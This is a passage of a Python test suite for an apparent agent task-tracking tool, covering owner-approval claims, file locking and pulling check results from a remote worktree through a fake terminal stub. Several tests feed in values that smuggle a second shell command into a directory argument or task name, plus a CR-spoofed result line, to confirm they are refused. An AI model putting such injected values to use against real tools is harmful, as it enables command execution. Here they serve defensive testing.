        self.ok("todo", "checks", "t", "DATA CHECK")
        self.assertEqual(self.remove_dc(question=self.QB).returncode, 0)
        gd = self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip()
        path = os.path.join(gd, "agent_owner_claims.json")
        with open(path) as fh:
            data = json.load(fh)
        (key, v), = data.items()
        if isinstance(v, dict) and "claims" in v:
            v = v["claims"][0]
        with open(path, "w") as fh:
            json.dump({key: v}, fh)                      # the old shape: one dict per key
        self.assertEqual(self.sign(question=self.QB).returncode, 0)
        self.assertEqual(self.remove_dc(question=self.QB).returncode, 0)   # the same action again: allowed
        r = self.sign(task="u", question=self.QB)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)

    def test_block_pair_publish_with_the_signs_means_is_refused(self):
        self.ok("todo", "checks", "t", "DATA CHECK")
        self.assertEqual(self.remove_dc(question=self.QB).returncode, 0)
        self.assertEqual(self.sign(question=self.QB).returncode, 0)
        r = self.af("todo", "target", "t", "production", "--owner-quote", "ok", "--means", "merge t", "--question", self.QB)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used", r.stderr)

    def test_sign_alone_then_publish_with_the_same_means_is_refused(self):
        self.assertEqual(self.sign(question="1. Merge t? A. yes B. wait").returncode, 0)
        r = self.af("todo", "target", "t", "production", "--owner-quote", "ok", "--means", "merge t",
                    "--question", "1. Merge t? A. yes B. wait")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used for check OWNER SIGN on t", r.stderr)

    def test_two_runs_at_once_keep_both_claims(self):
        # two real processes (the case flock must handle); never threads: run_py changes the process cwd and env
        procs = [self.repo.popen("agent-file.sh", "todo", "target", t, "production", "--owner-quote", "q" + t,
                                 "--means", "publish " + t, "--question", "k" + t) for t in ("t", "u")]
        codes, outs = [], []
        for pr in procs:
            out, err = pr.communicate()
            codes.append(pr.returncode)
            outs.append("stdout=%r stderr=%r" % (out, err))
        self.assertEqual(codes, [0, 0], "\n".join(outs))
        self.assertEqual(len(self.claims()), 2, "\n".join(outs))

    def test_two_todo_writes_at_the_same_instant_both_land(self):
        # claims-race-fix: Todo.set wrote one shared agent_todo.txt.tmp and re-used a stale read; two writers started
        # at the same instant gave FileNotFoundError (exit 1) or a lost line. A barrier makes it fail every time.
        bindir = os.path.join(os.path.dirname(HERE), "bin")
        code = ("import sys, time; sys.path.insert(0, %r); import agent_checks as c; root, name, t0 = sys.argv[1:4]; "
                "td = c.Todo(root); f = td.fields(name); f.append('x'); "
                "time.sleep(max(0, float(t0) - time.time())); td.set(name, f)") % bindir
        for rnd in range(5):
            with self.subTest(rnd=rnd):
                d = tempfile.mkdtemp()
                self.addCleanup(shutil.rmtree, d, True)
                subprocess.run(["git", "init", "-q", d], check=True)
                with open(os.path.join(d, "agent_todo.txt"), "w") as fh:
                    fh.write("a | o | w\nb | o | w\n")
                t0 = str(time.time() + 0.5)
                procs = [subprocess.Popen([sys.executable, "-c", code, d, n, t0], stdout=subprocess.PIPE,
                                          stderr=subprocess.PIPE, text=True) for n in ("a", "b")]
                res = [pr.communicate() + (pr.returncode,) for pr in procs]
                with open(os.path.join(d, "agent_todo.txt")) as fh:
                    got = fh.read()
                self.assertEqual([r[2] for r in res], [0, 0], repr(res))
                self.assertEqual(got, "a | o | w | x\nb | o | w | x\n", repr(res))

    def _todo_in_repo(self, text):
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        subprocess.run(["git", "init", "-q", d], check=True)
        path = os.path.join(d, "agent_todo.txt")
        with open(path, "w") as fh:
            fh.write(text)
        return d, path

    def test_set_refuses_when_the_line_was_removed_meanwhile(self):
        sys.path.insert(0, os.path.join(os.path.dirname(HERE), "bin"))
        import agent_checks as c
        d, path = self._todo_in_repo("a | o | w\nb | o | w\nc | o | w\n")
        td = c.Todo(d)
        f = td.fields("a") + ["x"]
        with open(path, "w") as fh:               # another writer drops a after our first read
            fh.write("b | o | w\nc | o | w\n")
        with self.assertRaises(c.Refuse) as cm:
            td.set("a", f)
        self.assertEqual(str(cm.exception), "todo line a was removed meanwhile; nothing written")
        with open(path) as fh:
            self.assertEqual(fh.read(), "b | o | w\nc | o | w\n")

    def test_set_refuses_on_an_empty_todo_file(self):
        sys.path.insert(0, os.path.join(os.path.dirname(HERE), "bin"))
        import agent_checks as c
        d, path = self._todo_in_repo("a | o | w\n")
        td = c.Todo(d)
        f = td.fields("a") + ["x"]
        with open(path, "w") as fh:
            fh.write("")
        with self.assertRaises(c.Refuse) as cm:
            td.set("a", f)
        self.assertIn("removed meanwhile; nothing written", str(cm.exception))
        with open(path) as fh:
            self.assertEqual(fh.read(), "")

    def test_a_held_lock_ends_in_a_refusal_naming_the_lock_file(self):
        sys.path.insert(0, os.path.join(os.path.dirname(HERE), "bin"))
        import agent_checks as c, fcntl
        d, path = self._todo_in_repo("a | o | w\n")
        gd = c.common_dir(d)
        old = c.LOCK_WAIT
        c.LOCK_WAIT = 0.3
        self.addCleanup(setattr, c, "LOCK_WAIT", old)
        with open(os.path.join(gd, "agent_todo.lock"), "a") as other:
            fcntl.flock(other, fcntl.LOCK_EX)
            td = c.Todo(d)
            with self.assertRaises(c.Refuse) as cm:
                td.set("a", td.fields("a") + ["x"])
        self.assertIn("agent_todo.lock", str(cm.exception))
        self.assertEqual(len(str(cm.exception).splitlines()), 1)
        with open(path) as fh:
            self.assertEqual(fh.read(), "a | o | w\n")

    def test_a_damaged_claim_file_is_not_overwritten(self):
        gd = self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip()
        path = os.path.join(gd, "agent_owner_claims.json")
        for bad in ("{not json", "[1, 2]"):
            with self.subTest(bad=bad):
                with open(path, "w") as fh:
                    fh.write(bad)
                before = self.todo()
                r = self.target("t", question=self.Q1)
                self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
                self.assertEqual(len(r.stderr.strip().splitlines()), 1, r.stderr)
                self.assertIn("agent_owner_claims.json is damaged", r.stderr)
                with open(path) as fh:
                    self.assertEqual(fh.read(), bad)
                self.assertEqual(self.todo(), before)


@only_own
class TestApprovalTailClaims(ApprovalCase):
    """approval-tail (requirements/approval-tail.md): the claim key and the pair test read the canonical assistant line
    that verify names (canonical: ...), not the passed --question; the OWNER SIGN claim comes before its CHECK line."""

    LINE = "1. Skip DATA CHECK and sign OWNER SIGN for t? Recommendation: yes"
    BARE = "1. Skip DATA CHECK and sign OWNER SIGN for t?"

    def stub(self, canon, pid="p1"):
        base = self.repo.base
        with open(os.path.join(base, "prompt.id"), "w") as fh:
            fh.write(pid)
        with open(os.path.join(base, "canon.line"), "w") as fh:
            fh.write(canon)
        self.repo.write_bin_script("agent-owner-order.sh",
            "#!/usr/bin/env bash\necho 'OWNER ORDER verified ~/.claude/projects/-r/s1.jsonl 2026-11-26 08:40'\n"
            "echo 'match: \"x\"'\nfor a in \"$@\"; do [ \"$a\" = --with-id ] && echo \"prompt: $(cat %s/prompt.id)\" "
            "&& echo \"canonical: $(cat %s/canon.line)\"; done\nexit 0\n" % (base, base))

    def claims(self):
        gd = self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip()
        path = os.path.join(gd, "agent_owner_claims.json")
        if not os.path.exists(path):
            return {}
        with open(path) as fh:
            return json.load(fh)

    def target(self, task, question, means=None):
        return self.af("todo", "target", task, "production", "--owner-quote", "ok", "--means", means or "publish " + task,
                       "--question", question)

    def remove_dc(self, question):
        return self.af("todo", "checks", "t", "--remove", "DATA CHECK", "--owner-quote", "ok", "--means", "leave out DATA CHECK of t",
                       "--question", question)

    def sign(self, question, task="t"):
        return self.af("check", task, "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "ok", "--means", "merge " + task,
                       "--question", question)

    def setUp(self):
        super().setUp()
        self.stub(self.LINE)
        self.ok("todo", "add", "u", "small", "another", "10")

    def test_two_texts_of_one_line_are_one_key_for_another_action(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", "ok", "--means", "publish t", "--question", self.BARE)
        for q in (self.LINE, self.BARE + " tail"):
            r = self.target("u", q)
            self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
            self.assertIn("already used for todo target on t", r.stderr)
        self.assertEqual(len(self.claims()), 1)

    def test_two_texts_of_one_line_for_the_same_action_are_allowed(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", "ok", "--means", "publish t", "--question", self.BARE)
        self.ok("todo", "target", "t", "production", "--owner-quote", "ok", "--means", "publish t", "--question", self.LINE)
        (key, rec), = self.claims().items()
        self.assertTrue(key.endswith("\n" + self.LINE), key)           # keyed by the canonical line

    def test_the_pair_works_when_the_matched_line_names_both_blocks(self):
        self.ok("todo", "checks", "t", "DATA CHECK")
        self.assertEqual(self.remove_dc(self.BARE).returncode, 0)
        r = self.sign(self.LINE)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_a_tail_that_adds_owner_sign_to_a_line_without_it_is_refused(self):
        self.stub("1. Skip DATA CHECK for t? Recommendation: yes")
        self.ok("todo", "checks", "t", "DATA CHECK")
        self.assertEqual(self.remove_dc("1. Skip DATA CHECK for t?").returncode, 0)
        r = self.sign("1. Skip DATA CHECK for t? and sign OWNER SIGN")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used for todo checks on t", r.stderr)

    def test_a_refused_owner_sign_claim_leaves_no_check_line(self):
        self.assertEqual(self.sign(self.BARE).returncode, 0)
        before = self.state()
        r = self.sign(self.LINE, task="u")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertEqual(len(r.stderr.strip().splitlines()), 1, r.stderr)
        self.assertEqual(self.state(), before)
        self.assertEqual(len(self.claims()), 1)

    def test_a_question_with_no_canonical_line_is_refused_not_passed_through(self):
        self.repo.write_bin_script("agent-owner-order.sh",
            "#!/usr/bin/env bash\necho 'OWNER ORDER verified ~/.claude/projects/-r/s1.jsonl 2026-11-26 08:40'\n"
            "echo 'prompt: p1'\nexit 0\n")
        r = self.target("t", self.BARE)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertEqual(len(r.stderr.strip().splitlines()), 1, r.stderr)
        self.assertIn("named no assistant line", r.stderr)
        self.assertEqual(self.claims(), {})

    def test_an_old_claim_under_the_passed_text_is_still_read(self):
        gd = self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip()
        old = {"command": "todo target", "task": "t", "means": "publish t", "block": "", "at": "2026-11-26 08:41"}
        with open(os.path.join(gd, "agent_owner_claims.json"), "w") as fh:
            json.dump({"record p1\n" + self.BARE: old}, fh)       # written before approval-tail: keyed by the passed text
        r = self.target("u", self.BARE)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("already used for todo target on t", r.stderr)
        self.ok("todo", "target", "t", "production", "--owner-quote", "ok", "--means", "publish t", "--question", self.BARE)
        with open(os.path.join(gd, "agent_owner_claims.json")) as fh:
            self.assertEqual(json.load(fh), {"record p1\n" + self.BARE: old})   # nothing stored was rewritten


@only_own
class TestApprovalTailItems(ApprovalCase):
    """approval-tail fix order 2: the claim key is the prompt record plus the ITEM ID (the number of the numbered
    question whose span holds the matched unit; 0 outside any), so one owner prompt gives one claim per numbered
    question. The stub runs the real matching of agent_owner_order on a message file."""

    def stub(self, message):
        base = self.repo.base
        with open(os.path.join(base, "msg.txt"), "w") as fh:
            fh.write(message)
        py = ("import sys\nsys.path.insert(0, %r)\nimport agent_owner_order as oo\n"
              "a = sys.argv[1:]\nq = a[a.index('--question') + 1] if '--question' in a else None\n"
              "got = oo.canonical_match(q, open(%r).read()) if q else None\n"
              "if q and got is None:\n    print('OWNER ORDER not verified: the question is not in the assistant message before that prompt')\n    sys.exit(1)\n"
              "print('OWNER ORDER verified ~/.claude/projects/-r/s1.jsonl 2026-11-26 08:40')\nprint('prompt: p1')\n"
              "if got:\n    print('canonical: ' + got[0])\n    print('item: ' + got[1])\n"
              % (self.repo.plugin_bin, os.path.join(base, "msg.txt")))
        with open(os.path.join(base, "stub.py"), "w") as fh:
            fh.write(py)
        self.repo.write_bin_script("agent-owner-order.sh",
                                   "#!/usr/bin/env bash\nexec python3 %s \"$@\"\n" % os.path.join(base, "stub.py"))

    def claims(self):
        gd = self.git("rev-parse", "--path-format=absolute", "--git-common-dir").strip()
        path = os.path.join(gd, "agent_owner_claims.json")
        if not os.path.exists(path):
            return {}
        with open(path) as fh:
            return json.load(fh)

    def setUp(self):
        super().setUp()
        for t in ("u", "v", "w"):
            self.ok("todo", "add", t, "small", "task " + t, "10")

    def go(self, task, question):
        return self.af("todo", "target", task, "production", "--owner-quote", "ok", "--means", "publish " + task,
                       "--question", question)

    def run_questions(self, message, questions):
        """One claim per question for another task each: -> the list of exit codes."""
        self.stub(message)
        return [self.go(t, q).returncode for t, q in zip(("t", "u", "v", "w"), questions)]

    def test_a_two_items_and_the_answer_options_are_two_claims(self):
        codes = self.run_questions("1. Publish u now? 2. Publish v now? A. yes B. no",
                                   ["1. Publish u now?", "2. Publish v now?", "A. yes B."])
        self.assertEqual(codes, [0, 0, 1])
        self.assertEqual(len(self.claims()), 2)

    def test_b_a_recommendation_sentence_belongs_to_its_item(self):
        codes = self.run_questions("1. Publish u now? Recommendation: yes. 2. Publish v now? Recommendation: yes.",
                                   ["1. Publish u now?", "2. Publish v now?", "Recommendation: yes."])
        self.assertEqual(codes, [0, 0, 1])

    def test_c_a_number_inside_a_sentence_is_not_an_item(self):
        codes = self.run_questions("1. Bump to version 2. Then publish u? 2. Publish v now?",
                                   ["2. Publish v now?", "Then publish u?", "1. Bump to version 2."])
        self.assertEqual(codes, [0, 0, 1])          # "Then publish u?" is item 1; "1. Bump..." is item 1 too
        self.assertEqual(len(self.claims()), 2)

    def test_a_recommendation_line_under_item_2_is_item_2(self):
        self.stub("1. Publish u now?\n2. Publish v now?\nRecommendation: yes\nA. yes\n")
        self.assertEqual(self.go("t", "2. Publish v now?").returncode, 0)
        for q in ("Recommendation: yes", "A. yes"):
            r = self.go("u", q)
            self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
            self.assertIn("already used for todo target on t", r.stderr)
        self.assertEqual(self.go("u", "1. Publish u now?").returncode, 0)

    def test_a_message_without_numbered_items_allows_one_claim(self):
        self.stub("Shall I publish t? Or wait for the review?\nRecommendation: yes")
        self.assertEqual(self.go("t", "Shall I publish t?").returncode, 0)
        for q in ("Or wait for the review?", "Recommendation: yes"):
            self.assertEqual(self.go("u", q).returncode, 1)
        self.assertEqual(len(self.claims()), 1)

    def test_one_claim_per_numbered_question_answered(self):
        self.stub("1. Publish t now? A. yes B. no\n2. Publish u now? A. yes B. no\n3. Publish v now? A. yes B. no")
        codes = [self.go(t, q).returncode for t, q in (("t", "1. Publish t now? A. yes B. no"),
                                                       ("u", "2. Publish u now? A. yes B. no"),
                                                       ("v", "3. Publish v now? A. yes B. no"),
                                                       ("w", "A. yes B. no"))]
        self.assertEqual(codes, [0, 0, 0, 1])      # "A. yes B. no" is no whole unit of the message: refused
        self.assertEqual(len(self.claims()), 3)

    def test_the_same_action_again_and_the_canonical_text_is_kept_for_display(self):
        self.stub("1. Publish t now? Recommendation: yes")
        self.assertEqual(self.go("t", "1. Publish t now?").returncode, 0)
        self.assertEqual(self.go("t", "1. Publish t now? Recommendation: yes").returncode, 0)
        (rec,) = self.claims().values()
        self.assertEqual(rec["canonical"], "1. Publish t now? Recommendation: yes")


@only_own
class TestRelayedFrom(ApprovalCase):
    """R3: a relayed owner order is verified where he typed it (the sender's repo) and the record says so."""

    def setUp(self):
        super().setUp()
        self.sender = sender_repo(self.repo.base)      # FIX ORDER 2 S3: a repo whose main manager lock exists

    def repo_arg(self, args):
        return args[args.index("--repo") + 1]

    def test_r3_todo_add_verifies_in_the_sender_repo(self):
        r = self.add_p("--owner-quote", "merge the export fix to main after done", "--means", "publish p to production",
                       "--relayed-from", self.sender)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.repo_arg(self.calls()[-1]), self.sender)
        self.assertEqual(self.words()["p"]["publish"]["relayed_from"], self.sender)

    def test_r3_the_gate_prints_where_he_typed_it(self):
        self.ok("todo", "checks", "t", "UI CHECK,OWNER SIGN")
        self.ok("todo", "checks", "t", "--remove", "UI CHECK", "--owner-quote", "skip the ui check for t please",
                "--means", "leave out UI CHECK for t", "--relayed-from", self.sender)
        self.assertEqual(self.repo_arg(self.calls()[-1]), self.sender)
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes, the new roles are fine",
                "--means", "sign the new roles of t", "--relayed-from", self.sender)
        self.assertIn("| relayed from: %s |" % self.sender, self.state().strip().splitlines()[-1])
        n = len(self.calls())
        r = self.gate()
        self.assertIn('OWNER WORDS skip UI CHECK: "skip the ui check for t please" (typed 2026-11-26 08:40) read as: '
                      'leave out UI CHECK for t | relayed from %s' % self.sender, r.stdout.splitlines())
        self.assertIn('OWNER WORDS OWNER SIGN: "yes, the new roles are fine" (typed 2026-11-26 08:40) read as: '
                      'sign the new roles of t | relayed from %s' % self.sender, r.stdout.splitlines())
        # transcript-retention: the gate reads the stored sign, it does not read the sender's transcript days later
        self.assertEqual(self.calls()[n:], [], "the sign is not verified again: the stored claim is believed")

    def test_r3_todo_target_takes_it_too(self):
        self.ok("todo", "target", "t", "production", "--owner-quote", "the footer one can go live", "--means",
                "publish t to production", "--relayed-from", self.sender)
        self.assertEqual(self.repo_arg(self.calls()[-1]), self.sender)

    def test_s3_the_folder_must_be_a_repo_with_a_main_manager(self):
        plain = os.path.join(self.repo.base, "plain-folder")
        os.makedirs(plain)
        no_lock = sender_repo(self.repo.base, "no-lock-repo", mark=None)
        for folder in (plain, no_lock):
            with self.subTest(folder=folder):
                r = self.add_p("--owner-quote", "merge the export fix to main after done", "--means", "publish p",
                               "--relayed-from", folder)
                self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
                self.assertIn("main manager", r.stdout + r.stderr)
                self.assertNotIn("p | ", self.todo())
        closed = sender_repo(self.repo.base, "closed-repo", mark="agent_main.closed")
        r = self.add_p("--owner-quote", "merge the export fix to main after done", "--means", "publish p",
                       "--relayed-from", closed)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_r3_bad_uses_are_refused(self):
        for extra in (("--owner-quote", "merge the export fix to main", "--means", "publish p", "--relayed-from", "rel/path"),
                      ("--means", "publish p", "--relayed-from", self.sender)):
            with self.subTest(extra=extra):
                r = self.add_p(*extra)
                self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
                self.assertNotIn("p | ", self.todo())


class TestFieldPrefixes(unittest.TestCase):
    """estimate-improve fix order 2 A: a field name that is the prefix of another never matches it."""

    def test_stage_is_not_the_stage_log(self):
        sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "bin"))
        import importlib
        import agent_checks
        agent_checks = importlib.reload(agent_checks)
        f = ["x", "big", "w", "est 80m", "est0 60m", "added 20m", "stage log brief 0, tests 30",
             "started 2026-11-13 08:00", "stage tests since 2026-11-13 11:00"]
        self.assertEqual(agent_checks.field_of(f, "stage"), "tests since 2026-11-13 11:00")
        self.assertEqual(agent_checks.field_index(f, "stage"), 8)
        self.assertEqual(agent_checks.field_of(f, "est"), "80m")
        self.assertEqual(agent_checks.field_of(f, "stage log"), "brief 0, tests 30")
        self.assertIsNone(agent_checks.field_of(f[:8], "stage"))


class TestQuoteLineBreaks(unittest.TestCase):
    """requirements/shop-issues.md row 11 (a): a line break in --owner-quote becomes one space."""

    def av(self, quote, means="publish x", question=None):
        sys.path.insert(0, os.path.join(os.path.dirname(HERE), "bin"))
        import agent_checks
        return agent_checks.approval_values("check", quote, means, question)

    def test_lines_fold_to_one_space(self):
        for raw in ("1. ok\n2. no need\n5. ok", "1. ok\r\n2. no need\r\n5. ok", "1. ok \r 2. no need  \n\n  5. ok",
                    "1. ok\n\n2. no need\n5. ok\n"):
            with self.subTest(raw=raw):
                self.assertEqual(self.av(raw)[0], "1. ok 2. no need 5. ok")

    def test_other_line_separators_fold_too(self):
        self.assertEqual(self.av("1. ok\x0b2. no\x0c3. a\x854. b 5. c  6. d")[0],
                         "1. ok 2. no 3. a 4. b 5. c 6. d")

    def test_means_and_question_still_refuse_a_line_break(self):
        from agent_checks import Refuse
        with self.assertRaises(Refuse):
            self.av("yes", means="a\nb")
        with self.assertRaises(Refuse):
            self.av("yes", question="a\nb")

    def test_a_pipe_separator_is_still_refused(self):
        from agent_checks import Refuse
        for raw in ("yes | no", "yes\n | no"):
            with self.assertRaises(Refuse):
                self.av(raw)


FAKE_ORCA = r'''#!/usr/bin/env python3
# a fake orca: the "machine" is this computer; a terminal runs each sent text with sh in its worktree,
# wraps what it prints at 80 columns (the echo of the text included), and a read returns that tail.
import json, os, subprocess, sys, textwrap
D = os.environ["FAKE_ORCA_DIR"]
a = sys.argv[1:]
def opt(n):
    return a[a.index(n) + 1] if n in a else None
def out(res, ok=True, code=0):
    print(json.dumps({"ok": ok, "result": res} if ok else {"ok": False, "error": {"code": res}}))
    sys.exit(code)
with open(os.path.join(D, "log"), "a") as f:
    f.write(" ".join(a) + "\n")
if a[:2] == ["environment", "list"]:
    out({"environments": [{"name": "pc2"}]})
env = opt("--environment")
if env != "pc2":
    out("no_environment", False, 1)
if a[:2] == ["terminal", "create"]:
    p = (opt("--worktree") or "")[5:]
    if not os.path.isdir(p):
        out("worktree_not_found", False, 1)
    open(os.path.join(D, "cwd"), "w").write(p)
    out({"terminal": {"handle": "h1"}})
if a[:2] == ["terminal", "send"]:
    cwd = open(os.path.join(D, "cwd")).read()
    text = opt("--text")
    r = subprocess.run(["sh", "-c", text], cwd=cwd, capture_output=True, text=True)
    lines = []
    for l in (text + "\n" + r.stdout).split("\n"):
        lines += textwrap.wrap(l, 80, drop_whitespace=False, break_long_words=True) or [""]
    if os.environ.get("FAKE_ORCA_SHORT"):      # a part that lost a character
        lines = [l[:-1] if l.startswith("PULL ") and l.split(" ")[2:3] == ["1"] else l for l in lines]
    open(os.path.join(D, "tail"), "w").write("\n".join(lines))
    out({"sent": True})
if a[:2] == ["terminal", "read"]:
    t = open(os.path.join(D, "tail")).read().split("\n") if os.path.exists(os.path.join(D, "tail")) else []
    if os.environ.get("FAKE_ORCA_BADTERM"):
        out({"terminal": "oops"})
    out({"terminal": {"tail": t, "latestCursor": "1", "status": "running"}})
if a[:2] == ["terminal", "close"]:
    out({"closed": True})
out("unknown", False, 1)
'''


class TestChecksPull(Case):
    """checks pull: the task's CHECK lines of a worktree on another machine (through orca) are filed in the main
    repo by the same code as checks gather."""

    def setUp(self):
        super().setUp()
        self.fake = os.path.join(self.repo.base, "fake_orca")
        os.makedirs(self.fake)
        with open(os.path.join(self.fake, "orca"), "w") as fh:
            fh.write(FAKE_ORCA)
        os.chmod(os.path.join(self.fake, "orca"), 0o755)
        self.remote = os.path.join(self.repo.base, "remote wt's")
        os.makedirs(self.remote)
        self.env = {"PATH": self.fake + os.pathsep + os.environ["PATH"], "FAKE_ORCA_DIR": self.fake,
                    "AGENT_PULL_WAIT_S": "20"}

    def remote_state(self, text):
        with open(os.path.join(self.remote, "agent_state.txt"), "w") as fh:
            fh.write(text)

    def pull(self, task="t", machine="pc2", path=None):
        return self.af("checks", "pull", task, "--environment", machine, "--dir", path or self.remote, env=self.env)

    def one_line_refusal(self, r, words):
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertEqual(len(r.stderr.strip().splitlines()), 1, r.stderr)
        self.assertIn(words, r.stderr)

    def log(self):
        with open(os.path.join(self.fake, "log")) as fh:
            return fh.read().splitlines()

    def orca_calls(self):
        return self.log() if os.path.exists(os.path.join(self.fake, "log")) else []

    LONG = "CHECK t BUILD: pass | by t Deputy | at abc123 | " + "long evidence " * 40 + "| 2026-12-10 09:00"

    def test_pull_files_only_the_tasks_lines_like_gather(self):
        lines = ["CHECK t PR REVIEW: pass | by t Check | at abc | ok | 2026-12-10 09:00",
                 self.LONG,
                 "CHECK other BUILD: pass | by x | at abc | ok | 2026-12-10 09:00",
                 "CHECK t2 BUILD: pass | by x | at abc | ok | 2026-12-10 09:00",
                 "STAGE t: build"]
        self.remote_state("\n".join(lines) + "\n")
        r = self.ok("checks", "pull", "t", "--environment", "pc2", "--dir", self.remote, env=self.env)
        self.assertEqual(r.stdout.strip(), "checks pull: t 2 lines")
        main = self.state()
        self.assertEqual([l for l in main.splitlines() if l.startswith("CHECK t ")], [lines[0], lines[1]])
        self.assertNotIn("CHECK other", main)
        self.assertNotIn("CHECK t2", main)
        # gather files the same lines from a local copy
        copy = os.path.join(self.repo.base, "copy")
        os.makedirs(copy)
        shutil.copy(os.path.join(self.remote, "agent_state.txt"), copy)
        with open(os.path.join(self.repo.dir, "agent_state.txt"), "w") as fh:
            fh.write("")
        self.ok("checks", "gather", "t", "--dir", copy)
        self.assertEqual(self.state(), main)

    def test_a_second_pull_adds_nothing_and_the_terminal_is_closed(self):
        self.remote_state(self.LONG + "\n")
        self.ok("checks", "pull", "t", "--environment", "pc2", "--dir", self.remote, env=self.env)
        r = self.ok("checks", "pull", "t", "--environment", "pc2", "--dir", self.remote, env=self.env)
        self.assertEqual(r.stdout.strip(), "checks pull: t 0 lines")
        self.assertEqual(self.state().count(self.LONG), 1)
        log = self.log()
        self.assertEqual(len([l for l in log if l.startswith("terminal close")]),
                         len([l for l in log if l.startswith("terminal create")]))
        self.assertTrue(all("--environment pc2" in l for l in log if l.startswith("terminal")), log)

    def test_no_such_machine(self):
        self.remote_state(self.LONG + "\n")
        self.one_line_refusal(self.pull(machine="nope"), "no such machine")
        self.assertNotIn("CHECK t", self.state())

    def test_no_such_folder_on_the_machine(self):
        self.one_line_refusal(self.pull(path=self.remote + "/gone"), "gone")

    def test_no_file(self):
        self.one_line_refusal(self.pull(), "no agent_state.txt")

    def test_no_check_lines_for_the_task(self):
        self.remote_state("CHECK other BUILD: pass | by x | at a | ok | 2026-12-10 09:00\nSTAGE t: x\n")
        self.one_line_refusal(self.pull(), "no CHECK lines for t")
        self.assertNotIn("CHECK other", self.state())

    def test_usage(self):
        for args in (["checks", "pull", "t", "--dir", self.remote],
                     ["checks", "pull", "t", "--environment", "pc2"],
                     ["checks", "pull"]):
            r = self.af(*args, env=self.env)
            self.assertEqual(r.returncode, 2, r.stdout + r.stderr)
            self.assertIn("usage", r.stderr)

    # -- core review fix order 1: a pulled line is never one gather would not file

    def results_of(self, task):
        sys.path.insert(0, os.path.join(ROOT, "bin"))
        import agent_checks
        return agent_checks.read_results([os.path.join(self.repo.dir, "agent_state.txt")], task)

    def test_a_lone_cr_ends_a_line_so_no_spoofed_result_for_another_task(self):
        self.remote_state("CHECK a BUILD: pass | by a | at x | ok | 2026-12-10 09:00"
                          "\rCHECK b CORE REVIEW: pass | by r | at x | ok | 2026-12-10 09:00\n")
        r = self.pull(task="a")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("CHECK b", self.state())
        self.assertEqual(self.results_of("b"), {})
        self.assertEqual(self.results_of("a").keys(), {"BUILD"})

    def test_a_crlf_file_is_filed_once(self):
        self.remote_state("CHECK t BUILD: pass | by t | at x | ok | 2026-12-10 09:00\r\nSTAGE t: x\r\n")
        self.assertEqual(self.pull().stdout.strip(), "checks pull: t 1 lines")
        self.assertEqual(self.pull().stdout.strip(), "checks pull: t 0 lines")
        self.assertNotIn("\r", self.state())

    def test_a_nul_byte_refuses_the_pull(self):
        with open(os.path.join(self.remote, "agent_state.txt"), "wb") as fh:
            fh.write(b"CHECK t BUILD: pass | by t | at x | ok | 2026-12-09 09:00\n"
                     b"CHECK t BUILD: fail | by t | at x | ok\0 | 2026-12-10 09:00\n")
        self.one_line_refusal(self.pull(), "NUL byte")
        self.assertNotIn("CHECK t", self.state())

    def test_a_control_character_in_dir_is_refused_before_orca(self):
        marker = os.path.join(self.repo.base, "INJECTED")
        self.one_line_refusal(self.pull(path="/no/such\x15touch " + marker + " #"), "printable ASCII")
        self.assertEqual(self.orca_calls(), [])
        self.assertFalse(os.path.exists(marker))

    def test_a_non_ascii_character_in_dir_is_refused_before_orca(self):
        self.one_line_refusal(self.pull(path="/x\u00a0touch Y #"), "printable ASCII")
        self.assertEqual(self.orca_calls(), [])

    def test_an_invalid_utf8_byte_in_a_utf8_locale_files_what_gather_files(self):
        self.env["LC_ALL"] = "en_US.UTF-8"
        with open(os.path.join(self.remote, "agent_state.txt"), "wb") as fh:
            fh.write(b"CHECK t BUILD: pass | by t \xff | at x | ok | 2026-12-10 09:00\n")
        r = self.pull()
        self.assertEqual(r.returncode, 0, r.stderr)
        pulled = self.state()
        with open(os.path.join(self.repo.dir, "agent_state.txt"), "w") as fh:
            fh.write("")
        self.ok("checks", "gather", "t", "--dir", self.remote)
        self.assertEqual(self.state(), pulled)
        self.assertIn("CHECK t BUILD", pulled)

    def test_a_bad_task_name_is_refused_before_orca(self):
        for task in ("a b", "-x", "a;b", "a\nb"):
            self.one_line_refusal(self.pull(task=task), "task name")
        self.assertEqual(self.orca_calls(), [])

    def test_a_part_that_is_too_short_is_refused(self):
        self.remote_state(self.LONG + "\n")
        self.env["FAKE_ORCA_SHORT"] = "1"
        self.one_line_refusal(self.pull(), "incomplete answer")
        self.assertNotIn("CHECK t", self.state())

    def test_an_orca_answer_without_a_terminal_dict_is_a_refusal(self):
        self.remote_state(self.LONG + "\n")
        self.env.update({"FAKE_ORCA_BADTERM": "1", "AGENT_PULL_WAIT_S": "1"})
        self.one_line_refusal(self.pull(), "no answer")


class TestExamplesRedProof(Case):
    """examples-red-proof: an EXAMPLES TEST pass is filed only with proof of a red run (or an explicit no-red)."""

    def head(self):
